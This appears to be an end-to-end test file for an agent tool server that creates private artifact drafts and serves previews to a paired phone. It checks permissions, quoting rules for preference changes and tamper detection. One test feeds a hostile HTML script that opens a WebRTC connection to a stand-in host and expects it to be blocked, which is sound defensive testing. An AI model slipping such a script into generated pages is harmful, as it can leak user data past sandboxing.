import { afterEach, beforeEach, describe, expect, spyOn, test } from "bun:test";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { z } from "zod";

import { sha256Hex } from "../../core/hash";
import { ARTIFACTS_DIR } from "../../core/paths";
import * as platform from "../../core/platform";
import { HOME } from "../../core/platform";
import { artifactRoutes } from "../../host/http/artifact-routes";
import { admittedPort, type Verify } from "../../host/http/auth";
import { publicPortRoutes } from "../../host/http/server";
import { pairedAccessTokenOf } from "../../test-data/connector/paired-token";
import { parseArtifactRef } from "../../wire/artifact-wire";
import { register } from "../assignments/assignment-writes";
import { turnsIn } from "../main-session/main-session-turn-state";
import type { AgentPower } from "../runtimes/contract";
import { issueTurnCredential } from "../runtimes/session-tool-credentials";
import {
  agentToolRpcOf,
  callAgentToolOf,
  fetchAtReadsOf,
  listAgentTools,
  on,
  seeding,
  setup,
} from "../test-support/test-agent-service";
import { agentToolRequestHandler } from "./agent-tool-server";

const originalCodexHome = process.env.CODEX_HOME;
const originalClaudeConfigDir = process.env.CLAUDE_CONFIG_DIR;
const tempDirs: string[] = [];

const makeTempDir = () => {
  const dir = mkdtempSync(join(tmpdir(), "life-artifact-e2e-"));
  tempDirs.push(dir);
  return dir;
};

const restoreEnv = (key: string, prev: string | undefined) => {
  if (prev === undefined) {
    delete process.env[key];
  } else {
    process.env[key] = prev;
  }
};

beforeEach(() => {
  delete process.env.CODEX_HOME;
  delete process.env.CLAUDE_CONFIG_DIR;
  rmSync(ARTIFACTS_DIR, { force: true, recursive: true });
  rmSync(HOME, { force: true, recursive: true });
});

afterEach(() => {
  rmSync(ARTIFACTS_DIR, { force: true, recursive: true });
  rmSync(HOME, { force: true, recursive: true });
  for (const dir of tempDirs.splice(0)) {
    rmSync(dir, { force: true, recursive: true });
  }
  restoreEnv("CODEX_HOME", originalCodexHome);
  restoreEnv("CLAUDE_CONFIG_DIR", originalClaudeConfigDir);
});

const McpSseResult = z.object({
  error: z.object({ message: z.string() }).optional(),
  result: z
    .object({
      content: z.array(z.object({ text: z.string().optional() })).optional(),
      isError: z.boolean().optional(),
    })
    .optional(),
});

/** Extracts the parsed MCP result payload from an SSE `tools/call` response. */
function toolAnswerOf(sse: string) {
  const line = sse.split("\n").find((l) => l.startsWith("data:"));
  const raw: unknown = JSON.parse(line !== undefined ? line.slice(5) : sse);
  const parsed = McpSseResult.parse(raw);
  const text = parsed.error?.message ?? parsed.result?.content?.[0]?.text ?? "";
  return {
    isError: parsed.error !== undefined || parsed.result?.isError === true,
    text,
  };
}

/** Extracts the text payload from an SSE MCP `tools/call` response returned by `callAgentToolOf`. */
function toolTextOf(sse: string): string {
  return toolAnswerOf(sse).text;
}

/** Extracts and parses the JSON object inside a tool response, stripping any `<life_data ...>` wrapper. */
function toolJsonOf<T>(sse: string, schema: z.ZodType<T>): T {
  const text = toolTextOf(sse).trim();
  const start = text.indexOf("{");
  const end = text.lastIndexOf("}");
  const raw: unknown = JSON.parse(text.slice(start, end + 1));
  return schema.parse(raw);
}

/** Opens one main-session turn with explicit words and flags for synthetic end-to-end tests. */
function openMainTurn(
  t: ReturnType<typeof setup>,
  mainId: string,
  text: string,
  options: {
    cause?: string;
    isStopped?: boolean;
    isTap?: boolean;
    power?: AgentPower;
  } = {}
) {
  const assignment = on(t.agentService, mainId);
  seeding(t.agentService.db).run(
    "update turn set ended_at = ? where agent_id = ? and ended_at is null",
    [new Date().toISOString(), mainId]
  );
  const turnId = Number(
    seeding(t.agentService.db).run(
      "insert into turn (agent_id, assignment_id, cause, started_at) values (?, ?, ?, ?)",
      [
        mainId,
        assignment.id,
        options.cause ?? "main_ask",
        new Date().toISOString(),
      ]
    ).lastInsertRowid
  );
  turnsIn(t.agentService.db).set(turnId, {
    acts: [],
    entry: turnId,
    followUps: new Map(),
    isStopped: options.isStopped ?? false,
    isTap: options.isTap ?? false,
    say: () => undefined,
    words: [{ ask: `test-${turnId}`, isSpoken: false, screen: "null", text }],
  });
  const grant = issueTurnCredential(t.agentService.db, {
    agentId: mainId,
    assignmentId: assignment.id,
    power: options.power ?? "full",
    subjectId: assignment.matter_id ?? null,
    turnId,
  });
  return { assignment, key: grant.key, turnId };
}

async function callWithKey(
  t: ReturnType<typeof setup>,
  agentId: string,
  key: string,
  name: string,
  args: object
) {
  const res = await agentToolRequestHandler(t.agentService)(
    new Request(`http://127.0.0.1/mcp/${agentId}`, {
      body: JSON.stringify({
        id: 1,
        jsonrpc: "2.0",
        method: "tools/call",
        params: { arguments: args, name },
      }),
      headers: {
        accept: "application/json, text/event-stream",
        authorization: `Bearer ${key}`,
        "content-type": "application/json",
      },
      method: "POST",
    })
  );
  return toolAnswerOf(await res.text());
}

describe("end-to-end private artifact creation and paired phone preview", () => {
  test("agent creates private drafts via narrow tools and paired phone alone fetches verified preview", async () => {
    const t = setup();
    const { agentService } = t;
    const mainId = register(agentService, {
      brief: "Main",
      role: "main",
      runtime: "fake",
    });
    const said = "Use 'Made with Life' as my default artifact footer.";
    openMainTurn(t, mainId, said);

    // 1. Agent reads context before choosing format; read stays pure (creates no files on disk).
    const ctx = toolJsonOf(
      await callAgentToolOf(t, mainId, "read_artifact_context", {}),
      z.object({
        capabilities: z.object({
          markdownRenderer: z.string(),
          publicSharingEnabled: z.boolean(),
        }),
        preferences: z.object({ footer: z.string().nullable() }),
      })
    );
    expect(existsSync(ARTIFACTS_DIR)).toBe(false);
    expect(ctx.capabilities.markdownRenderer).toBe("bun-markdown");
    expect(ctx.capabilities.publicSharingEnabled).toBe(false);
    expect(ctx.preferences.footer).toBe("Hosted by me with Life");

    // 2. Main session updates standing footer preference ONLY when quoting owner words.
    const unquoted = toolTextOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        footer: "Forged",
        said: "not in current turn",
      })
    );
    expect(unquoted).toContain("Quote the owner's standing preference change");

    const updated = toolJsonOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        footer: "Made with Life",
        said,
      }),
      z.object({ preferences: z.object({ footer: z.string().nullable() }) })
    );
    expect(updated.preferences.footer).toBe("Made with Life");

    // 3. Agent creates a synthetic private Markdown trip guide draft.
    const created = toolJsonOf(
      await callAgentToolOf(t, mainId, "create_artifact_draft", {
        format: "markdown",
        source:
          "# Lisbon Weekend\n\n| Stop | Area |\n|---|---|\n| Tram 28 | Alfama |",
        title: "Lisbon Weekend",
      }),
      z.object({
        artifactId: z.string(),
        digest: z.string(),
        previewLink: z.string(),
        previewRef: z.string(),
        revisionId: z.string(),
        status: z.object({
          externallyVerified: z.boolean(),
          local: z.string(),
          published: z.string(),
        }),
        style: z.object({ footer: z.string().nullable() }),
        wrapperDigest: z.string(),
      })
    );
    expect(created.status.local).toBe("draft");
    expect(created.status.published).toBe("off");
    expect(created.status.externallyVerified).toBe(false);
    expect(created.style.footer).toBe("Made with Life");
    expect(created.previewLink).toBe(
      `[Lisbon Weekend](life:${created.previewRef})`
    );
    const parsedRef = parseArtifactRef(created.previewRef);
    expect(parsedRef).toEqual({
      artifactId: created.artifactId,
      revisionId: created.revisionId,
    });

    // 4. Hostile standalone HTML input (including WebRTC script) fails closed at the agent tool boundary.
    const hostileText = toolTextOf(
      await callAgentToolOf(t, mainId, "create_artifact_draft", {
        format: "html",
        source:
          "<script>new RTCPeerConnection({iceServers:[{urls:'stun:evil.example.test'}]});</script>",
        title: "Hostile",
      })
    );
    expect(hostileText).toContain("forbidden_script");

    // 4b. Safe declarative interactive HTML calculator succeeds and escapes brackets in previewLink label.
    const calcCreated = toolJsonOf(
      await callAgentToolOf(t, mainId, "create_artifact_draft", {
        format: "html",
        source:
          '<main><input name="a" type="number" value="10"><output data-calc="a * 2">20</output></main>',
        title: "Split [Draft]",
      }),
      z.object({
        artifactId: z.string(),
        previewLink: z.string(),
        previewRef: z.string(),
      })
    );
    expect(calcCreated.previewLink).toBe(
      `[Split \\[Draft\\]](life:${calcCreated.previewRef})`
    );

    // 5. Public port mounts `/artifacts/*` behind admission (unauthenticated -> 401; ordinary app -> 403).
    const publicApp = publicPortRoutes();
    const atPublic = (path: string, init?: RequestInit) =>
      publicApp.request(`https://life.example.test${path}`, init);
    const ordinaryAppToken = await pairedAccessTokenOf(atPublic);

    const manifestPath = `/artifacts/${created.artifactId}/revisions/${created.revisionId}/manifest`;
    const previewPath = `/artifacts/${created.artifactId}/revisions/${created.revisionId}/preview`;

    expect((await atPublic(manifestPath)).status).toBe(401);
    expect((await atPublic(previewPath)).status).toBe(401);
    expect(
      (
        await atPublic(previewPath, {
          headers: { authorization: `Bearer ${ordinaryAppToken}` },
        })
      ).status
    ).toBe(403);

    // 6. Paired phone fetches verified manifest and exact preview HTML; revoked phone, generic app and agent are denied.
    const verify: Verify = (token) =>
      Promise.resolve(
        token
          ? {
              clientId: token,
              extra:
                token === "agent"
                  ? { agent: "worker" }
                  : token === "generic"
                    ? {}
                    : { phone: true },
              scopes: ["life:read"],
            }
          : { refusal: "invalid", why: "no token" }
      );
    const app = admittedPort(
      artifactRoutes({
        baseDir: ARTIFACTS_DIR,
        isPairedPhone: (clientId) => clientId === "phone",
      }),
      verify
    );
    const at = (path: string, token?: string) =>
      app.request(`https://life.example.test${path}`, {
        headers:
          token !== undefined ? { authorization: `Bearer ${token}` } : {},
      });

    expect((await at(previewPath)).status).toBe(401);
    expect((await at(previewPath, "generic")).status).toBe(403);
    expect((await at(previewPath, "agent")).status).toBe(403);
    expect((await at(previewPath, "revoked-phone")).status).toBe(403);

    const manifestRes = await at(manifestPath, "phone");
    expect(manifestRes.status).toBe(200);
    const manifestBody = z
      .object({
        manifest: z.object({ digest: z.string() }),
        status: z.object({ published: z.string() }),
      })
      .parse(await manifestRes.json());
    expect(manifestBody.manifest.digest).toBe(created.digest);
    expect(manifestBody.status.published).toBe("off");

    const previewRes = await at(previewPath, "phone");
    expect(previewRes.status).toBe(200);
    // Life serves no web pages: paired /preview delivers exact verified bytes as a binary attachment.
    expect(previewRes.headers.get("content-type")).toBe(
      "application/octet-stream"
    );
    expect(previewRes.headers.get("content-disposition")).toBe(
      'attachment; filename="artifact-preview.bin"'
    );
    expect(previewRes.headers.get("x-content-type-options")).toBe("nosniff");
    expect(previewRes.headers.get("cache-control")).toBe("no-store");
    expect(previewRes.headers.get("x-frame-options")).toBe("DENY");
    expect(previewRes.headers.get("x-life-artifact-digest")).toBe(
      created.digest
    );
    const previewBytes = new Uint8Array(await previewRes.arrayBuffer());
    expect(sha256Hex(previewBytes)).toBe(created.wrapperDigest);
    const previewHtml = Buffer.from(previewBytes).toString("utf8");
    expect(previewHtml).toContain("Lisbon Weekend");
    expect(previewHtml).toContain("Made with Life");
    expect(previewHtml).toContain('sandbox=""');

    // Tampered revision on disk returns 409 conflict (fail closed).
    writeFileSync(
      join(
        ARTIFACTS_DIR,
        "drafts",
        created.artifactId,
        "revisions",
        created.revisionId,
        "wrapper.html"
      ),
      "<html>tampered</html>",
      "utf8"
    );
    expect((await at(previewPath, "phone")).status).toBe(409);
  });

  test("one-time optional frontend-design offer, native skill roots, standing preferences and disabled/removed lifecycle", async () => {
    const t = setup();
    const { agentService } = t;
    const mainId = register(agentService, {
      brief: "Main",
      role: "main",
      runtime: "fake",
    });

    const codexHome = makeTempDir();
    process.env.CODEX_HOME = codexHome;

    const StyleSchema = z.object({
      footer: z.string().nullable(),
      themeSwitch: z.boolean(),
      useLifeTheme: z.boolean(),
    });
    const OfferSchema = z.object({
      decidedAt: z.string().optional(),
      scope: z.string().optional(),
      source: z.string().optional(),
      status: z.string(),
      version: z.string().optional(),
    });
    const PrefsSchema = StyleSchema.extend({
      defaultShareDays: z.number().nullable(),
      designSkill: z.string().nullable().optional(),
      designSkillOffer: OfferSchema,
    });
    const ContextSchema = z.object({
      designSkills: z.object({
        installed: z.array(
          z.object({
            disabled: z.boolean(),
            name: z.string(),
            path: z.string(),
          })
        ),
        offerState: OfferSchema,
        preferredAvailable: z.string().nullable(),
        shouldOfferFrontendDesign: z.boolean(),
      }),
      preferences: PrefsSchema,
    });
    const readContext = async () =>
      toolJsonOf(
        await callAgentToolOf(t, mainId, "read_artifact_context", {}),
        ContextSchema
      );

    // Turn 1: owner asks for a trip guide (never mentions frontend-design).
    openMainTurn(t, mainId, "Make a weekend trip guide for Kyoto.");

    // Pure context read shows eligible one-time offer and writes nothing to disk.
    const ctx1 = await readContext();
    expect(existsSync(ARTIFACTS_DIR)).toBe(false);
    expect(ctx1.designSkills.preferredAvailable).toBeNull();
    expect(ctx1.designSkills.shouldOfferFrontendDesign).toBe(true);
    expect(ctx1.designSkills.offerState.status).toBe("unoffered");

    const draft1 = toolJsonOf(
      await callAgentToolOf(t, mainId, "create_artifact_draft", {
        format: "markdown",
        source: "# Kyoto\n\n- Fushimi Inari",
        style: { footer: null, themeSwitch: false },
        title: "Kyoto Weekend",
      }),
      z.object({ style: StyleSchema })
    );
    expect(draft1.style).toEqual({
      footer: null,
      themeSwitch: false,
      useLifeTheme: true,
    });

    // Narrow offer recording from authorized full main turn works WITHOUT a fictitious user quote.
    const recordedOffer = toolJsonOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        designSkillOffer: {
          scope: "user",
          source: "reviewed-pinned-frontend-design",
          status: "offered",
          version: "1.0.0",
        },
      }),
      z.object({ preferences: PrefsSchema })
    );
    expect(recordedOffer.preferences.designSkillOffer.status).toBe("offered");
    expect(recordedOffer.preferences.designSkillOffer.scope).toBe("user");
    expect(recordedOffer.preferences.designSkillOffer.decidedAt).toBeTruthy();
    expect(recordedOffer.preferences.footer).toBe("Hosted by me with Life");

    // Turn 2: owner ignores the offer completely and asks for another artifact -> NO repeated nag.
    openMainTurn(t, mainId, "Make a packing checklist.");
    const ctx2 = await readContext();
    expect(ctx2.designSkills.shouldOfferFrontendDesign).toBe(false);
    expect(ctx2.designSkills.offerState.status).toBe("offered");

    const repeatOffer = toolAnswerOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        designSkillOffer: {
          scope: "user",
          source: "reviewed-pinned-frontend-design",
          status: "offered",
          version: "1.0.0",
        },
      })
    );
    expect(repeatOffer.isError).toBe(true);
    expect(repeatOffer.text).toContain("not eligible");

    // Turn 2b: owner declines with a short whole-turn reply ("No") -> matches folded whole ask cleanly.
    openMainTurn(t, mainId, "No");
    const declinedRecord = toolJsonOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        designSkillOffer: { status: "declined" },
        said: "no",
      }),
      z.object({ preferences: PrefsSchema })
    );
    expect(declinedRecord.preferences.designSkillOffer.status).toBe("declined");
    expect((await readContext()).designSkills.shouldOfferFrontendDesign).toBe(
      false
    );

    // Turn 3: owner explicitly approves install (quoted in `said`) and installs into CODEX_HOME/skills.
    const approveQuote = "Yes, install frontend-design in my user skills.";
    openMainTurn(t, mainId, approveQuote);
    const installedRecord = toolJsonOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        designSkillOffer: {
          scope: "user",
          source: "reviewed-pinned-frontend-design",
          status: "installed",
          version: "1.0.0",
        },
        said: approveQuote,
      }),
      z.object({ preferences: PrefsSchema })
    );
    expect(installedRecord.preferences.designSkillOffer.status).toBe(
      "installed"
    );

    const skillDir = join(codexHome, "skills", "frontend-design");
    mkdirSync(skillDir, { recursive: true });
    writeFileSync(
      join(skillDir, "SKILL.md"),
      "---\nname: frontend-design\n---\n# frontend-design\n",
      "utf8"
    );

    const withCodexSkill = await readContext();
    expect(withCodexSkill.designSkills.preferredAvailable).toBe(
      "frontend-design"
    );
    expect(withCodexSkill.designSkills.shouldOfferFrontendDesign).toBe(false);

    writeFileSync(
      join(codexHome, "config.toml"),
      `[[skills.config]]\npath = "${skillDir.replaceAll("\\", "\\\\")}"\nenabled = false\n`,
      "utf8"
    );
    const disabledViaCodex = await readContext();
    expect(disabledViaCodex.designSkills.preferredAvailable).toBeNull();
    expect(disabledViaCodex.designSkills.installed[0]?.disabled).toBe(true);
    expect(disabledViaCodex.designSkills.shouldOfferFrontendDesign).toBe(false);

    rmSync(skillDir, { force: true, recursive: true });
    rmSync(join(codexHome, "config.toml"), { force: true });
    const afterRemoval = await readContext();
    expect(afterRemoval.designSkills.installed).toEqual([]);
    expect(afterRemoval.designSkills.preferredAvailable).toBeNull();
    expect(afterRemoval.designSkills.shouldOfferFrontendDesign).toBe(false);

    // Turn 4: owner updates standing style & custom replacement preferences using curly quotes / real phrasing.
    const prefTurn =
      "Use neutral styling without Life theme, remove the default footer, hide the theme switch, default shares to 14 days, and use my ‘studio-design’ skill.";
    openMainTurn(t, mainId, prefTurn);
    const replacementDir = join(HOME, ".codex", "skills", "studio-design");
    mkdirSync(replacementDir, { recursive: true });
    writeFileSync(
      join(replacementDir, "SKILL.md"),
      "---\nname: studio-design\n---\n# Studio Design\n",
      "utf8"
    );
    const updatedStanding = toolJsonOf(
      await callAgentToolOf(t, mainId, "update_artifact_preferences", {
        defaultShareDays: 14,
        designSkill: "studio-design",
        footer: null,
        said: "use my 'studio-design' skill",
        themeSwitch: false,
        useLifeTheme: false,
      }),
      z.object({ preferences: PrefsSchema })
    );
    expect(updatedStanding.preferences).toMatchObject({
      defaultShareDays: 14,
      designSkill: "studio-design",
      footer: null,
      themeSwitch: false,
      useLifeTheme: false,
    });

    const ctxAfterStanding = await readContext();
    expect(ctxAfterStanding.designSkills.preferredAvailable).toBe(
      "studio-design"
    );
    expect(ctxAfterStanding.preferences.defaultShareDays).toBe(14);

    const inheritedDraft = toolJsonOf(
      await callAgentToolOf(t, mainId, "create_artifact_draft", {
        format: "markdown",
        source: "# Notes\n\nPlain neutral draft.",
        title: "Neutral Notes",
      }),
      z.object({ style: StyleSchema })
    );
    expect(inheritedDraft.style).toEqual({
      footer: null,
      themeSwitch: false,
      useLifeTheme: false,
    });
  });

  test("permission negatives, smuggling refusals and tool help guidance", async () => {
    const t = setup();
    const { agentService } = t;
    const mainId = register(agentService, {
      brief: "Main",
      role: "main",
      runtime: "fake",
    });
    const workerId = register(agentService, {
      brief: "Worker",
      runtime: "fake",
    });

    // 1. Worker (full) cannot call update_artifact_preferences (even narrow offer).
    const workerOffer = toolAnswerOf(
      await callAgentToolOf(t, workerId, "update_artifact_preferences", {
        designSkillOffer: { status: "offered" },
      })
    );
    expect(workerOffer.isError).toBe(true);

    // 2. Reader (reads-power worker) cannot call read_artifact_context, create_artifact_draft or update_artifact_preferences.
    for (const toolName of [
      "read_artifact_context",
      "create_artifact_draft",
      "update_artifact_preferences",
    ]) {
      const readerRes = toolAnswerOf(
        await agentToolRpcOf(
          agentService,
          "mcp",
          workerId,
          {
            method: "tools/call",
            params: { arguments: {}, name: toolName },
          },
          "reads"
        )
      );
      expect(readerRes.isError).toBe(true);
    }

    const expectDenied = async (key: string, name: string, args: object) => {
      expect((await callWithKey(t, mainId, key, name, args)).isError).toBe(
        true
      );
    };

    // 3-6. Reads-power, stopped, tap and off-turn main calls cannot record offer or mutate preferences/drafts.
    const readsMain = openMainTurn(
      t,
      mainId,
      "Use 'Custom' as my default footer.",
      { power: "reads" }
    );
    await expectDenied(readsMain.key, "update_artifact_preferences", {
      designSkillOffer: { status: "offered" },
    });
    await expectDenied(readsMain.key, "update_artifact_preferences", {
      footer: "Custom",
      said: "Use 'Custom' as my default footer.",
    });
    await expectDenied(readsMain.key, "create_artifact_draft", {
      format: "markdown",
      source: "# Blocked",
      title: "Blocked",
    });

    const stoppedMain = openMainTurn(
      t,
      mainId,
      "Use 'Stopped' as my default footer.",
      { isStopped: true }
    );
    await expectDenied(stoppedMain.key, "update_artifact_preferences", {
      designSkillOffer: { status: "offered" },
    });
    await expectDenied(stoppedMain.key, "update_artifact_preferences", {
      footer: "Stopped",
      said: "Use 'Stopped' as my default footer.",
    });

    const tapMain = openMainTurn(t, mainId, "Tap label", { isTap: true });
    await expectDenied(tapMain.key, "update_artifact_preferences", {
      designSkillOffer: { status: "offered" },
    });

    const offTurn = openMainTurn(t, mainId, "Off turn", {
      cause: "first turn",
    });
    await expectDenied(offTurn.key, "update_artifact_preferences", {
      designSkillOffer: { status: "offered" },
    });

    // 7. Full main turn smuggling negatives: cannot combine standing preference with narrow offer, omit `said` for
    // standing preference or declined/installed, pass forged short substring, reset to `unoffered` or send empty patch.
    const fullMain = openMainTurn(t, mainId, "Make a note about lunch.");
    for (const badPatch of [
      { designSkillOffer: { status: "offered" }, footer: "Smuggled" },
      { footer: "No quote" },
      { footer: null, said: "no" },
      { designSkillOffer: { status: "declined" } },
      {
        designSkillOffer: { status: "unoffered" },
        said: "Make a note about lunch.",
      },
      { said: "Make a note about lunch." },
    ]) {
      await expectDenied(fullMain.key, "update_artifact_preferences", badPatch);
    }

    // 8. Narrow offer is refused when frontend-design is already installed and disabled (no overwrite/nag).
    const disabledSkill = join(HOME, ".codex", "skills", "frontend-design");
    mkdirSync(disabledSkill, { recursive: true });
    writeFileSync(
      join(disabledSkill, "SKILL.md"),
      "---\nname: frontend-design\nenabled: false\n---\n",
      "utf8"
    );
    await expectDenied(fullMain.key, "update_artifact_preferences", {
      designSkillOffer: { status: "offered" },
    });
    expect(existsSync(ARTIFACTS_DIR)).toBe(false);

    // 9. Tool descriptions and help pages guide context-before-creation, optional skill use, offline fallback,
    // reviewed source/version/scope + integrity/license, no user data, and no automatic reinstall.
    const own = spyOn(platform, "isOwnLife").mockReturnValue(true);
    try {
      const mainTools = await listAgentTools(agentService, mainId, "full");
      const byName = new Map(
        mainTools.map((tool) => [tool.name, tool.description])
      );
      expect(byName.get("create_artifact_draft")).toContain(
        "read_artifact_context"
      );
      expect(byName.get("read_artifact_context")).toContain(
        "create_artifact_draft"
      );
      expect(byName.get("update_artifact_preferences")).toContain("said");

      const contextPage = await fetchAtReadsOf(
        agentService,
        mainId,
        "ask/read_artifact_context",
        "full"
      );
      for (const expected of [
        "CODEX_HOME/skills",
        "~/.codex/skills",
        "built-in styling",
        "source, version and install scope",
        "integrity and license",
        "no owner or artifact data",
        "auto-reinstall",
      ]) {
        expect(contextPage).toContain(expected);
      }

      const prefPage = await fetchAtReadsOf(
        agentService,
        mainId,
        "ask/update_artifact_preferences",
        "full"
      );
      for (const expected of [
        'status: "offered"',
        "`said` is not required",
        "integrity and license",
        "no user or artifact data",
      ]) {
        expect(prefPage).toContain(expected);
      }
    } finally {
      own.mockRestore();
    }
  });
});
